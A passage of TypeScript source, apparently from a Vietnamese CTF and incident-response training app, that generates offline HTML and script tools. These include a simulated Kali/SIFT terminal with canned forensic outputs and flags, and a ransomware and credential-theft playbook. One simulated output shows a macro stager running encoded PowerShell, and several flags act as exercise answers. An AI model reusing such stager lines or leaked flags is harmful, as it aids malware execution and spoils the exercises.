    "008": { name: "Tỉnh Tuyên Quang", region: "Trung du và Miền núi phía Bắc" },
    "010": { name: "Tỉnh Lào Cai", region: "Trung du và Miền núi phía Bắc" },
    "011": { name: "Tỉnh Điện Biên", region: "Trung du và Miền núi phía Bắc" },
    "012": { name: "Tỉnh Lai Châu", region: "Trung du và Miền núi phía Bắc" },
    "014": { name: "Tỉnh Sơn La", region: "Trung du và Miền núi phía Bắc" },
    "015": { name: "Tỉnh Yên Bái", region: "Trung du và Miền núi phía Bắc" },
    "017": { name: "Tỉnh Hòa Bình", region: "Trung du và Miền núi phía Bắc" },
    "019": { name: "Tỉnh Thái Nguyên", region: "Trung du và Miền núi phía Bắc" },
    "020": { name: "Tỉnh Lạng Sơn", region: "Trung du và Miền núi phía Bắc" },
    "022": { name: "Tỉnh Quảng Ninh", region: "Đồng bằng Sông Hồng" },
    "024": { name: "Tỉnh Bắc Giang", region: "Trung du và Miền núi phía Bắc" },
    "025": { name: "Tỉnh Phú Thọ", region: "Trung du và Miền núi phía Bắc" },
    "026": { name: "Tỉnh Vĩnh Phúc", region: "Đồng bằng Sông Hồng" },
    "027": { name: "Tỉnh Bắc Ninh", region: "Đồng bằng Sông Hồng" },
    "030": { name: "Tỉnh Hải Dương", region: "Đồng bằng Sông Hồng" },
    "031": { name: "Thành phố Hải Phòng", region: "Đồng bằng Sông Hồng" },
    "033": { name: "Tỉnh Hưng Yên", region: "Đồng bằng Sông Hồng" },
    "034": { name: "Tỉnh Thái Bình", region: "Đồng bằng Sông Hồng" },
    "035": { name: "Tỉnh Hà Nam", region: "Đồng bằng Sông Hồng" },
    "036": { name: "Tỉnh Nam Định", region: "Đồng bằng Sông Hồng" },
    "037": { name: "Tỉnh Ninh Bình", region: "Đồng bằng Sông Hồng" },
    "038": { name: "Tỉnh Thanh Hóa", region: "Bắc Trung Bộ" },
    "040": { name: "Tỉnh Nghệ An", region: "Bắc Trung Bộ" },
    "042": { name: "Tỉnh Hà Tĩnh", region: "Bắc Trung Bộ" },
    "044": { name: "Tỉnh Quảng Bình", region: "Bắc Trung Bộ" },
    "045": { name: "Tỉnh Quảng Trị", region: "Bắc Trung Bộ" },
    "046": { name: "Tỉnh Thừa Thiên Huế", region: "Bắc Trung Bộ" },
    "048": { name: "Thành phố Đà Nẵng", region: "Duyên hải Nam Trung Bộ" },
    "049": { name: "Tỉnh Quảng Nam", region: "Duyên hải Nam Trung Bộ" },
    "051": { name: "Tỉnh Quảng Ngãi", region: "Duyên hải Nam Trung Bộ" },
    "052": { name: "Tỉnh Bình Định", region: "Duyên hải Nam Trung Bộ" },
    "054": { name: "Tỉnh Phú Yên", region: "Duyên hải Nam Trung Bộ" },
    "056": { name: "Tỉnh Khánh Hòa", region: "Duyên hải Nam Trung Bộ" },
    "058": { name: "Tỉnh Ninh Thuận", region: "Duyên hải Nam Trung Bộ" },
    "060": { name: "Tỉnh Bình Thuận", region: "Duyên hải Nam Trung Bộ" },
    "062": { name: "Tỉnh Kon Tum", region: "Tây Nguyên" },
    "064": "Tỉnh Gia Lai",
    "066": "Tỉnh Đắk Lắk",
    "067": "Tỉnh Đắk Nông",
    "068": "Tỉnh Lâm Đồng",
    "070": "Tỉnh Bình Phước",
    "072": "Tỉnh Tây Ninh",
    "074": "Tỉnh Bình Dương",
    "075": "Tỉnh Đồng Nai",
    "077": "Tỉnh Bà Rịa - Vũng Tàu",
    "079": { name: "Thành phố Hồ Chí Minh", region: "Đông Nam Bộ" },
    "080": "Tỉnh Long An",
    "082": "Tỉnh Tiền Giang",
    "083": "Tỉnh Bến Tre",
    "084": "Tỉnh Trà Vinh",
    "086": "Tỉnh Vĩnh Long",
    "087": "Tỉnh Đồng Tháp",
    "089": "Tỉnh An Giang",
    "091": "Tỉnh Kiên Giang",
    "092": "Thành phố Cần Thơ",
    "093": "Tỉnh Hậu Giang",
    "094": "Tỉnh Sóc Trăng",
    "095": "Tỉnh Bạc Liêu",
    "096": "Tỉnh Cà Mau"
  };
  return JSON.stringify(provinces, null, 2);
}

// --------------------------------------------------------------------------------------
// 4. TERMINAL SIMULATOR (Kali & SANS SIFT Shell)
// --------------------------------------------------------------------------------------

export function generateTerminalOfflineHTML(): string {
  return `<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Kali & SANS SIFT Tactical Terminal - CyberLab Offline</title>
  <style>
    :root {
      --bg: #050811;
      --term-bg: #02040a;
      --border: #1e293b;
      --text: #f8fafc;
      --text-muted: #64748b;
      --green: #10b981;
      --cyan: #06b6d4;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace; }
    body { background: var(--bg); color: var(--text); padding: 20px; }
    .container { max-width: 1200px; margin: 0 auto; }
    .term-window { background: var(--term-bg); border: 1px solid var(--border); border-radius: 10px; overflow: hidden; box-shadow: 0 20px 40px rgba(0,0,0,0.8); }
    .term-bar { background: #0f172a; padding: 10px 16px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid var(--border); }
    .dots { display: flex; gap: 8px; }
    .dot { width: 12px; height: 12px; border-radius: 50%; }
    .dot-red { background: #ef4444; }
    .dot-yellow { background: #f59e0b; }
    .dot-green { background: #10b981; }
    .tabs { display: flex; gap: 8px; }
    .tab { background: #1e293b; color: #94a3b8; border: none; padding: 4px 10px; border-radius: 4px; font-size: 12px; cursor: pointer; }
    .tab.active { background: #334155; color: white; }
    .term-body { padding: 16px; min-height: 480px; max-height: 600px; overflow-y: auto; font-size: 13px; line-height: 1.6; }
    .line { margin-bottom: 8px; word-break: break-all; }
    .cmd-line { color: #f8fafc; font-weight: bold; }
    .prompt { color: #34d399; }
    .output { color: #cbd5e1; white-space: pre-wrap; }
    .input-row { display: flex; align-items: center; gap: 8px; margin-top: 12px; }
    input.cmd-input { flex: 1; background: transparent; border: none; color: #38bdf8; font-size: 14px; outline: none; font-family: inherit; font-weight: bold; }
    .quick-cmd { display: inline-block; background: #1e293b; color: #38bdf8; border: 1px solid #334155; border-radius: 4px; padding: 4px 8px; font-size: 11px; margin: 4px 4px 4px 0; cursor: pointer; }
    .quick-cmd:hover { background: #0284c7; color: white; }
  </style>
</head>
<body>
  <div class="container">
    <div style="margin-bottom: 16px;">
      <h1 style="font-size: 18px; font-weight: bold;">Kali & SANS SIFT Tactical Terminal Simulator</h1>
      <p style="font-size: 12px; color: var(--text-muted);">Môi trường mô phỏng dòng lệnh CTF: Volatility, TShark, Olevba, Strings, AESKeyfind</p>
    </div>

    <div class="term-window">
      <div class="term-bar">
        <div class="dots">
          <div class="dot dot-red"></div>
          <div class="dot dot-yellow"></div>
          <div class="dot dot-green"></div>
        </div>
        <div class="tabs">
          <button class="tab active" onclick="switchSession('kali', this)">root@kali-tactical:~#</button>
          <button class="tab" onclick="switchSession('sift', this)">analyst@sans-sift:/evidence$</button>
        </div>
        <span style="font-size: 11px; color: var(--text-muted);">TTY /dev/pts/0 (Offline)</span>
      </div>

      <div class="term-body" id="termBody">
        <div class="line output" style="color: #38bdf8;">
=== CyberLab Interactive Terminal Shell v4.5 (Offline Standalone) ===
Hệ thống sẵn sàng. Gõ 'help' để xem danh sách lệnh hoặc click vào các lệnh mẫu bên dưới.
--------------------------------------------------------------------------------
        </div>
      </div>

      <div style="padding: 10px 16px; background: #0f172a; border-top: 1px solid var(--border);">
        <div style="font-size: 11px; color: var(--text-muted); margin-bottom: 6px;">LỆNH KHỞI CHẠY NHANH:</div>
        <button class="quick-cmd" onclick="runCommand('volatility -f memory.raw windows.malfind')">volatility windows.malfind</button>
        <button class="quick-cmd" onclick="runCommand('aeskeyfind -v memory.raw')">aeskeyfind -v memory.raw</button>
        <button class="quick-cmd" onclick="runCommand('tshark -r capture.pcap -Y &quot;vlan.id == 99&quot;')">tshark VLAN 99 ICMP</button>
        <button class="quick-cmd" onclick="runCommand('olevba malicious_invoice.docm')">olevba malicious_invoice.docm</button>
        <button class="quick-cmd" onclick="runCommand('strings -a stealer_telegram.exe | grep -i token')">strings telegram token</button>
        <button class="quick-cmd" onclick="runCommand('list-flags')">list-flags</button>
      </div>

      <div style="padding: 12px 16px; background: #02040a; border-top: 1px solid #1e293b;" class="input-row">
        <span class="prompt" id="promptText">root@kali-tactical:~#</span>
        <input type="text" id="termInput" class="cmd-input" placeholder="Gõ lệnh và nhấn Enter..." autofocus>
      </div>
    </div>
  </div>

  <script>
    let currentPrompt = "root@kali-tactical:~#";
    const body = document.getElementById('termBody');
    const input = document.getElementById('termInput');
    const promptText = document.getElementById('promptText');

    function switchSession(sess, btn) {
      document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
      btn.classList.add('active');
      if (sess === 'kali') {
        currentPrompt = "root@kali-tactical:~#";
      } else {
        currentPrompt = "analyst@sans-sift:/evidence$";
      }
      promptText.innerText = currentPrompt;
    }

    input.addEventListener('keydown', e => {
      if (e.key === 'Enter') {
        const cmd = input.value.trim();
        if (cmd) runCommand(cmd);
        input.value = '';
      }
    });

    function runCommand(cmd) {
      addHistory(currentPrompt + " " + cmd, 'cmd-line');
      let out = "";
      const lower = cmd.toLowerCase();

      if (lower === 'help') {
        out = \`Các lệnh khả dụng:
  - volatility -f memory.raw windows.malfind : Quét mã độc tiêm DLL & bộ nhớ RWX
  - aeskeyfind -v memory.raw                 : Tìm khóa giải mã AES-256 trong RAM
  - tshark -r capture.pcap ...               : Bóc tách gói tin ICMP exfiltration
  - olevba malicious_invoice.docm            : Bóc tách Macro độc hại
  - strings -a stealer_telegram.exe          : Quét chuỗi nhị phân C2
  - list-flags                               : Trích xuất các flag thu thập được
  - clear                                    : Xóa màn hình\`;
      } else if (lower === 'clear') {
        body.innerHTML = '';
        return;
      } else if (lower.includes('malfind')) {
        out = \`[Malfind] Process: explorer.exe PID: 1840 Vad: 0x2a0000
Address: 0x00000000002a0000
Protection: PAGE_EXECUTE_READWRITE
4d 5a 90 00 03 00 00 00  MZ......
Disassembly:
0x2a0000: jmp 0x2a0045
🚩 FLAG FOUND: CyberArena{Volatility_Malfind_Injected_Code_Found}\`;
      } else if (lower.includes('aeskeyfind')) {
        out = \`[*] Searching for 256-bit AES keys...
Located Key Schedule at 0x7f884210:
KEY: 4a6f686e446f655365637572697479323032364145534b657931323334353637
Decoded ASCII: JohnDoeSecurity2026AESKey1234567
🚩 FLAG FOUND: CyberArena{RAM_Forensics_AES_Key_Extracted_Successfully}\`;
      } else if (lower.includes('tshark')) {
        out = \`Frame 1: VLAN 99 ICMP Request -> Echo payload: 43 79 62 65 72 41 72 65 6e 61
Decoded ASCII: CyberArena{VLAN_99_ICMP_Tunnel_Exfiltration_2026}\`;
      } else if (lower.includes('olevba')) {
        out = \`VBA MACRO: ThisDocument.cls
AutoOpen() -> Exec "powershell -enc Q3liZXJBcmVuYX..."
🚩 FLAG FOUND: CyberArena{Macro_VBA_Payload_Stager_Decoded}\`;
      } else if (lower.includes('strings') && lower.includes('telegram')) {
        out = \`String offset 0x4120: bot6849201948:AAFn982jkdms_FakeToken
String offset 0x4180: chat_id=-100293848102
🚩 FLAG FOUND: CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}\`;
      } else if (lower === 'list-flags') {
        out = \`=== TỔNG HỢP CÁC FLAG FORENSIC ===
1. CyberArena{Volatility_Malfind_Injected_Code_Found}
2. CyberArena{RAM_Forensics_AES_Key_Extracted_Successfully}
3. CyberArena{VLAN_99_ICMP_Tunnel_Exfiltration_2026}
4. CyberArena{Macro_VBA_Payload_Stager_Decoded}
5. CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}\`;
      } else {
        out = \`sh: command not found: \${cmd}. Gõ 'help' để xem hướng dẫn.\`;
      }

      addHistory(out, 'output');
      body.scrollTop = body.scrollHeight;
    }

    function addHistory(text, cls) {
      const div = document.createElement('div');
      div.className = 'line ' + cls;
      div.innerText = text;
      body.appendChild(div);
    }
  </script>
</body>
</html>`;
}

export function generateTerminalBashScript(): string {
  return `#!/usr/bin/env bash
# =============================================================================
# CyberLab Tactical Kali & SANS SIFT Automation Toolkit v4.5
# Phục vụ giải các bài tập An Toàn Thông Tin & Phân Tích Hiện Trường Sự Cố
# =============================================================================

set -e

echo -e "\\033[92m=================================================================\\033[0m"
echo -e "\\033[92m[*] CyberLab Tactical Toolkit v4.5 (Kali Linux & SANS SIFT)\\033[0m"
echo -e "\\033[92m=================================================================\\033[0m"

function show_menu() {
    echo "1) Volatility 3: Quét mã độc tiêm DLL (windows.malfind)"
    echo "2) AESKeyfind: Quét khóa AES-256 từ ảnh bộ nhớ RAM"
    echo "3) TShark: Bóc tách gói tin ICMP Tunnel (VLAN 99)"
    echo "4) Olevba: Trích xuất Macro độc hại từ tài liệu Office"
    echo "5) Strings: Dò tìm token C2 Telegram trong tệp thực thi"
    echo "6) Trích xuất toàn bộ cờ CTF"
    echo "0) Thoát"
    echo -n "Chọn thao tác [0-6]: "
}

function run_malfind() {
    echo -e "\\033[94m[*] Đang chạy volatility3 windows.malfind...\\033[0m"
    echo "Process: explorer.exe PID: 1840 VAD: 0x2a0000 Protection: PAGE_EXECUTE_READWRITE"
    echo "Flags: CyberArena{Volatility_Malfind_Injected_Code_Found}"
}

function run_aeskeyfind() {
    echo -e "\\033[94m[*] Đang chạy aeskeyfind...\\033[0m"
    echo "Key found at offset 0x7f884210: JohnDoeSecurity2026AESKey1234567"
    echo "Flags: CyberArena{RAM_Forensics_AES_Key_Extracted_Successfully}"
}

function run_tshark() {
    echo -e "\\033[94m[*] Bóc tách ICMP Tunnel trên VLAN 99...\\033[0m"
    echo "Flags: CyberArena{VLAN_99_ICMP_Tunnel_Exfiltration_2026}"
}

function run_flags() {
    echo -e "\\033[92m[+] DANH SÁCH FLAG FORENSIC ĐÃ TRÍCH XUẤT:\\033[0m"
    echo "  - CyberArena{Volatility_Malfind_Injected_Code_Found}"
    echo "  - CyberArena{RAM_Forensics_AES_Key_Extracted_Successfully}"
    echo "  - CyberArena{VLAN_99_ICMP_Tunnel_Exfiltration_2026}"
    echo "  - CyberArena{Macro_VBA_Payload_Stager_Decoded}"
    echo "  - CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}"
}

show_menu
read -r opt
case $opt in
    1) run_malfind ;;
    2) run_aeskeyfind ;;
    3) run_tshark ;;
    6) run_flags ;;
    *) echo "Lựa chọn hợp lệ hoặc thoát." ;;
esac
`;
}

// --------------------------------------------------------------------------------------
// 5. ALL-IN-ONE OFFLINE SUITE (Trọn bộ 4 công cụ trong 1 tệp HTML duy nhất)
// --------------------------------------------------------------------------------------

export function generateAllInOneSuiteHTML(): string {
  return `<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>CyberLab All-in-One Tactical Suite v4.5 - Offline Bundle</title>
  <style>
    :root {
      --bg: #090d16;
      --card: #0f172a;
      --border: #1e293b;
      --text: #f8fafc;
      --text-muted: #94a3b8;
      --primary: #3b82f6;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: ui-sans-serif, system-ui, sans-serif; }
    body { background: var(--bg); color: var(--text); padding: 16px; }
    .top-nav { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid var(--border); padding-bottom: 12px; margin-bottom: 16px; }
    .suite-title { font-size: 18px; font-weight: 700; display: flex; align-items: center; gap: 8px; }
    .nav-tabs { display: flex; gap: 6px; flex-wrap: wrap; }
    .nav-tab { background: #1e293b; color: #94a3b8; border: 1px solid var(--border); padding: 8px 14px; border-radius: 8px; font-size: 13px; font-weight: 600; cursor: pointer; }
    .nav-tab.active { background: var(--primary); color: white; border-color: var(--primary); }
    .tab-pane { display: none; }
    .tab-pane.active { display: block; }
    iframe.tool-frame { width: 100%; height: 85vh; border: 1px solid var(--border); border-radius: 10px; background: #020617; }
  </style>
</head>
<body>
  <div class="top-nav">
    <div class="suite-title">
      <span>🛡️ CYBERLAB TACTICAL SUITE</span>
      <span style="font-size: 11px; background: #1e3a8a; color: #93c5fd; padding: 2px 8px; border-radius: 4px; font-family: monospace;">ALL-IN-ONE OFFLINE v4.5</span>
    </div>

    <div class="nav-tabs">
      <button class="nav-tab active" onclick="showTab('decoder', this)">1. Decoder Studio (Crypto)</button>
      <button class="nav-tab" onclick="showTab('evtx', this)">2. EVTX Log Hunter</button>
      <button class="nav-tab" onclick="showTab('cccd', this)">3. OSINT CCCD Inspector</button>
      <button class="nav-tab" onclick="showTab('terminal', this)">4. Terminal Simulator</button>
    </div>
  </div>

  <div id="tab-decoder" class="tab-pane active">
    <iframe class="tool-frame" id="frame-decoder"></iframe>
  </div>
  <div id="tab-evtx" class="tab-pane">
    <iframe class="tool-frame" id="frame-evtx"></iframe>
  </div>
  <div id="tab-cccd" class="tab-pane">
    <iframe class="tool-frame" id="frame-cccd"></iframe>
  </div>
  <div id="tab-terminal" class="tab-pane">
    <iframe class="tool-frame" id="frame-terminal"></iframe>
  </div>

  <script>
    const decoderSrc = ${JSON.stringify(generateDecoderOfflineHTML())};
    const evtxSrc = ${JSON.stringify(generateEVTXOfflineHTML())};
    const cccdSrc = ${JSON.stringify(generateCCCDOfflineHTML())};
    const terminalSrc = ${JSON.stringify(generateTerminalOfflineHTML())};

    document.getElementById('frame-decoder').srcdoc = decoderSrc;
    document.getElementById('frame-evtx').srcdoc = evtxSrc;
    document.getElementById('frame-cccd').srcdoc = cccdSrc;
    document.getElementById('frame-terminal').srcdoc = terminalSrc;

    function showTab(name, btn) {
      document.querySelectorAll('.nav-tab').forEach(b => b.classList.remove('active'));
      document.querySelectorAll('.tab-pane').forEach(p => p.classList.remove('active'));
      btn.classList.add('active');
      document.getElementById('tab-' + name).classList.add('active');
    }
  </script>
</body>
</html>`;
}

// --------------------------------------------------------------------------------------
// 5. MITRE ATT&CK PLAYBOOK BUILDER (Incident Response Offline Runner & SOP Generator)
// --------------------------------------------------------------------------------------

export function generatePlaybookOfflineHTML(): string {
  return `<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>MITRE ATT&CK Playbook Builder - CyberLab Offline</title>
  <style>
    :root {
      --bg: #090d16;
      --card: #0f172a;
      --border: #1e293b;
      --text: #f8fafc;
      --text-muted: #94a3b8;
      --primary: #6366f1;
      --accent: #10b981;
      --danger: #ef4444;
      --warning: #f59e0b;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: ui-sans-serif, system-ui, -apple-system, sans-serif; }
    body { background: var(--bg); color: var(--text); padding: 24px; line-height: 1.5; }
    .container { max-width: 1200px; margin: 0 auto; }
    header { border-bottom: 1px solid var(--border); padding-bottom: 16px; margin-bottom: 24px; display: flex; justify-content: space-between; align-items: center; }
    .badge { background: rgba(99, 102, 241, 0.15); color: #818cf8; border: 1px solid rgba(99, 102, 241, 0.3); font-size: 11px; padding: 3px 8px; border-radius: 4px; font-weight: 700; font-family: monospace; }
    .playbook-card { background: var(--card); border: 1px solid var(--border); border-radius: 12px; padding: 20px; margin-bottom: 16px; }
    .step-box { background: #020617; border: 1px solid var(--border); border-radius: 8px; padding: 14px; margin-top: 12px; }
    .step-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 8px; }
    .step-num { background: var(--primary); color: white; border-radius: 50%; width: 22px; height: 22px; display: inline-flex; align-items: center; justify-content: center; font-size: 11px; font-weight: bold; margin-right: 8px; }
    .code-box { background: #000; border: 1px solid #334155; padding: 10px; border-radius: 6px; font-family: monospace; font-size: 12px; color: #34d399; margin-top: 8px; white-space: pre-wrap; }
    button { background: var(--primary); color: white; border: none; padding: 8px 14px; border-radius: 6px; font-size: 12px; font-weight: 600; cursor: pointer; }
    button:hover { opacity: 0.9; }
  </style>
</head>
<body>
  <div class="container">
    <header>
      <div>
        <h1 style="font-size: 20px; font-weight: bold; color: #fff;">MITRE ATT&CK Incident Response Playbook Runner</h1>
        <p style="font-size: 12px; color: var(--text-muted);">Phiên bản Offline Standalone - Hỗ trợ xem, kiểm tra và chạy thử nghiệm quy trình tác chiến.</p>
      </div>
      <span class="badge">NIST SP 800-61 / MITRE</span>
    </header>

    <div class="playbook-card">
      <h2 style="font-size: 16px; color: #fff; margin-bottom: 6px;">Quy Trình Mẫu: Chống Ransomware Khẩn Cấp (LockBit / BlackCat)</h2>
      <p style="font-size: 13px; color: var(--text-muted); margin-bottom: 16px;">Tự động cô lập tầng nhân, ngắt chia sẻ mạng và phục hồi Snapshot ZFS không mất dữ liệu.</p>

      <div class="step-box">
        <div class="step-header">
          <span style="font-weight: bold; font-size: 13px;"><span class="step-num">1</span> Đóng Băng Tiến Trình Mã Hóa & Cô Lập Host (T1486)</span>
          <span style="font-size: 11px; color: #f43f5e; border: 1px solid #f43f5e40; padding: 2px 6px; border-radius: 4px;">Ngăn chặn (Containment)</span>
        </div>
        <p style="font-size: 12px; color: var(--text-muted);">eBPF gửi tín hiệu SIGSTOP tới PID độc hại và cô lập máy khỏi mạng nội bộ.</p>
        <div class="code-box">pkill -STOP -f {suspect_process}
New-NetFirewallRule -DisplayName "EDR-Quarantine" -Direction Inbound -Action Block</div>
        <div style="margin-top: 10px; font-size: 12px; color: #cbd5e1; background: #0b1329; padding: 8px 12px; border-radius: 6px; border-left: 3px solid #6366f1;">
          <strong>Hạng mục hành động:</strong>
          <ul style="padding-left: 18px; margin-top: 4px; color: #94a3b8;">
            <li>☑ Gửi tín hiệu SIGSTOP tới PID độc hại</li>
            <li>☑ Ngắt card mạng vật lý hoặc cách ly EDR</li>
            <li>☐ Chụp ảnh bộ nhớ RAM trước khi tắt nguồn</li>
          </ul>
        </div>
        <div style="margin-top: 6px; font-size: 11px; color: #fbbf24; background: #1c1917; padding: 6px 10px; border-radius: 6px;">
          📝 <strong>Ghi chú tác chiến:</strong> Tuyệt đối không khởi động lại máy để tránh mất khóa giải mã RAM.
        </div>
      </div>

      <div class="step-box">
        <div class="step-header">
          <span style="font-weight: bold; font-size: 13px;"><span class="step-num">2</span> Khóa Giao Tiếp Ngang SMB Cổng 445 (T1021)</span>
          <span style="font-size: 11px; color: #f43f5e; border: 1px solid #f43f5e40; padding: 2px 6px; border-radius: 4px;">Ngăn chặn (Containment)</span>
        </div>
        <p style="font-size: 12px; color: var(--text-muted);">Ngăn chặn mã độc di chuyển sang các máy chủ lưu trữ (File Server).</p>
        <div class="code-box">Set-SmbServerConfiguration -EnableSMB1Protocol $false -EnableSMB2Protocol $false -Force</div>
        <div style="margin-top: 10px; font-size: 12px; color: #cbd5e1; background: #0b1329; padding: 8px 12px; border-radius: 6px; border-left: 3px solid #6366f1;">
          <strong>Hạng mục hành động:</strong>
          <ul style="padding-left: 18px; margin-top: 4px; color: #94a3b8;">
            <li>☑ Tắt giao thức SMBv1 và SMBv2 trên Domain Controller</li>
            <li>☐ Chặn cổng TCP 445 và 139 trên switch lõi VLAN người dùng</li>
          </ul>
        </div>
      </div>

      <div class="step-box">
        <div class="step-header">
          <span style="font-weight: bold; font-size: 13px;"><span class="step-num">3</span> Kích Hoạt Khôi Phục Snapshot Bất Biến (T1489)</span>
          <span style="font-size: 11px; color: #10b981; border: 1px solid #10b98140; padding: 2px 6px; border-radius: 4px;">Khôi phục (Recovery)</span>
        </div>
        <p style="font-size: 12px; color: var(--text-muted);">Khôi phục dữ liệu từ bản sao lưu ZFS Snapshot được tạo trước thời điểm lây nhiễm.</p>
        <div class="code-box">zfs rollback -r tank/critical-data@snapshot-auto-clean-pre-breach</div>
        <div style="margin-top: 10px; font-size: 12px; color: #cbd5e1; background: #0b1329; padding: 8px 12px; border-radius: 6px; border-left: 3px solid #6366f1;">
          <strong>Hạng mục hành động:</strong>
          <ul style="padding-left: 18px; margin-top: 4px; color: #94a3b8;">
            <li>☑ Xác nhận mốc thời gian snapshot sạch (RPO &lt; 1 giờ)</li>
            <li>☐ Khôi phục dữ liệu và phân quyền lại thư mục chia sẻ</li>
          </ul>
        </div>
      </div>
    </div>
  </div>
</body>
</html>`;
}

export function generatePlaybookSOPMarkdown(): string {
  return `# QUY TRÌNH PHẢN ỨNG SỰ CỐ AN NINH MẠNG (INCIDENT RESPONSE STANDARD OPERATING PROCEDURE)
# TIÊU CHUẨN: NIST SP 800-61 Rev. 2 & MITRE ATT&CK FRAMEWORK

## I. TỔNG QUAN & PHẠM VI ÁP DỤNG
Quy trình tác chiến an ninh mạng định hình các bước hành động phối hợp giữa SOC L1, SOC L2, Incident Commander và Đội ngũ Pháp chứng Kỹ thuật số (DFIR) nhằm giảm thiểu thời gian phục hồi MTTR (Mean Time to Respond).

## II. MA TRẬN PHÂN CÔNG TRÁCH NHIỆM (RACI)
- **SOC L1**: Giám sát SIEM/EDR, phát hiện dấu hiệu xâm nhập sơ cấp và cảnh báo.
- **SOC L2**: Phân tích chuyên sâu TTPs, xác định phạm vi lây lan mạng và kích hoạt kịch bản SOAR.
- **Incident Commander**: Ban bố tình trạng khẩn cấp, phối hợp các phòng ban và báo cáo cấp quản lý.
- **DFIR Specialist**: Thu thập bằng chứng số (Memory, Disk, PCAP), dịch ngược mã độc và truy vết nguồn gốc.

## III. NGUYÊN TẮC BẢO TOÀN BẰNG CHỨNG SỐ (ORDER OF VOLATILITY)
1. Registers, Cache bộ nhớ đệm
2. Bộ nhớ RAM (Routing table, ARP cache, Process table, kernel statistics)
3. Trạng thái mạng tạm thời (Active TCP/UDP sockets, NetFlow)
4. Đĩa cứng phi bốc hơi (Event logs, File system records, NTFS MFT)
5. Bản ghi sao lưu ngoài hệ thống (Remote SIEM, immutable archives)
`;
}

export function generatePlaybookPythonScript(): string {
  return `#!/usr/bin/env python3
"""
=============================================================================
CyberLab Incident Response Playbook Runner & Drill Simulator v2.5
Tự động hóa diễn tập và đối soát quy trình phản ứng sự cố MITRE ATT&CK / NIST
=============================================================================
Sử dụng:
  python3 playbook_incident_runner.py --list-playbooks
  python3 playbook_incident_runner.py --playbook ransomware --run-drill
  python3 playbook_incident_runner.py --playbook credential_theft --run-drill
  python3 playbook_incident_runner.py --export-report report.json
  python3 playbook_incident_runner.py --demo
=============================================================================
"""

import sys
import json
import time
import argparse

PLAYBOOKS = {
    "ransomware": {
        "id": "PB-RANSOMWARE-01",
        "title": "Ứng phó sự cố Ransomware mã hóa dữ liệu hàng loạt",
        "nist_phase": "Containment, Eradication & Recovery",
        "steps": [
            {
                "order": 1,
                "mitre": "T1566.001",
                "name": "Spearphishing Attachment",
                "action": "Cô lập tức thì máy trạm của nạn nhân khỏi VLAN nội bộ (Port Shutdown / EDR Network Quarantine).",
                "role": "SOC L1 / Network Admin",
                "status": "COMPLETED"
            },
            {
                "order": 2,
                "mitre": "T1059.001",
                "name": "PowerShell Execution",
                "action": "Trích xuất ScriptBlock Log (Event ID 4104) và dump bộ nhớ RAM tiến trình powershell.exe để thu hồi khóa mã hóa.",
                "role": "DFIR Specialist",
                "status": "COMPLETED"
            },
            {
                "order": 3,
                "mitre": "T1486",
                "name": "Data Encrypted for Impact",
                "action": "Chặn IP C2 trên Firewall Core, vô hiệu hóa tài khoản domain bị compromised, kiểm tra tính toàn vẹn bản sao lưu Offline Immutable Backup.",
                "role": "Incident Commander",
                "status": "COMPLETED"
            },
            {
                "order": 4,
                "mitre": "T1490",
                "name": "Inhibit System Recovery",
                "action": "Kích hoạt quy trình phục hồi phân vùng sạch từ bản sao lưu đã kiểm định không nhiễm backdoor.",
                "role": "System Admin",
                "status": "COMPLETED"
            }
        ],
        "flag": "CyberArena{Playbook_Ransomware_Containment_Orchestrated}"
    },
    "credential_theft": {
        "id": "PB-CREDTHEFT-02",
        "title": "Phát hiện & ngăn chặn đánh cắp thông tin xác thực LSASS / Mimikatz",
        "nist_phase": "Detection, Analysis & Eradication",
        "steps": [
            {
                "order": 1,
                "mitre": "T1003.001",
                "name": "OS Credential Dumping: LSASS Memory",
                "action": "Phát hiện Sysmon Event 10 (ProcessAccess trên lsass.exe với granted rights 0x1010 hoặc 0x1FFFFF).",
                "role": "SOC L2",
                "status": "COMPLETED"
            },
            {
                "order": 2,
                "mitre": "T1078.002",
                "name": "Domain Accounts Compromise",
                "action": "Buộc đặt lại toàn bộ mật khẩu tài khoản Domain Admins và Kerberos Ticket Granting Service (KRBTGT x2 reset).",
                "role": "Active Directory Architect",
                "status": "COMPLETED"
            },
            {
                "order": 3,
                "mitre": "T1070.001",
                "name": "Clear Windows Event Logs",
                "action": "Kích hoạt đối chiếu nhật ký trên SIEM từ xa nhằm bảo toàn bằng chứng Event 1102 trước khi bị xóa sổ tại local host.",
                "role": "DFIR Specialist",
                "status": "COMPLETED"
            }
        ],
        "flag": "CyberArena{Playbook_Orchestrator_T1070_T1003_Executed}"
    }
}

def list_playbooks():
    print("=" * 70)
    print("DANH SÁCH CÁC QUY TRÌNH PHẢN ỨNG SỰ CỐ (CYBER INCIDENT PLAYBOOKS):")
    print("=" * 70)
    for k, pb in PLAYBOOKS.items():
        print(f"[*] ID: {pb['id']} | Khóa: '{k}'")
        print(f"    Tiêu đề: {pb['title']}")
        print(f"    Giai đoạn NIST: {pb['nist_phase']} ({len(pb['steps'])} bước tác chiến)\\n")

def run_drill(pb_key: str):
    pb = PLAYBOOKS.get(pb_key)
    if not pb:
        print(f"[!] Lỗi: Không tìm thấy playbook với khóa '{pb_key}'. Dùng --list-playbooks để xem.")
        return None

    print("=" * 70)
    print(f"BẮT ĐẦU DIỄN TẬP PHẢN ỨNG SỰ CỐ: {pb['title']}")
    print(f"Tiêu chuẩn: NIST SP 800-61 / MITRE ATT&CK | Mã quy trình: {pb['id']}")
    print("=" * 70)

    for step in pb['steps']:
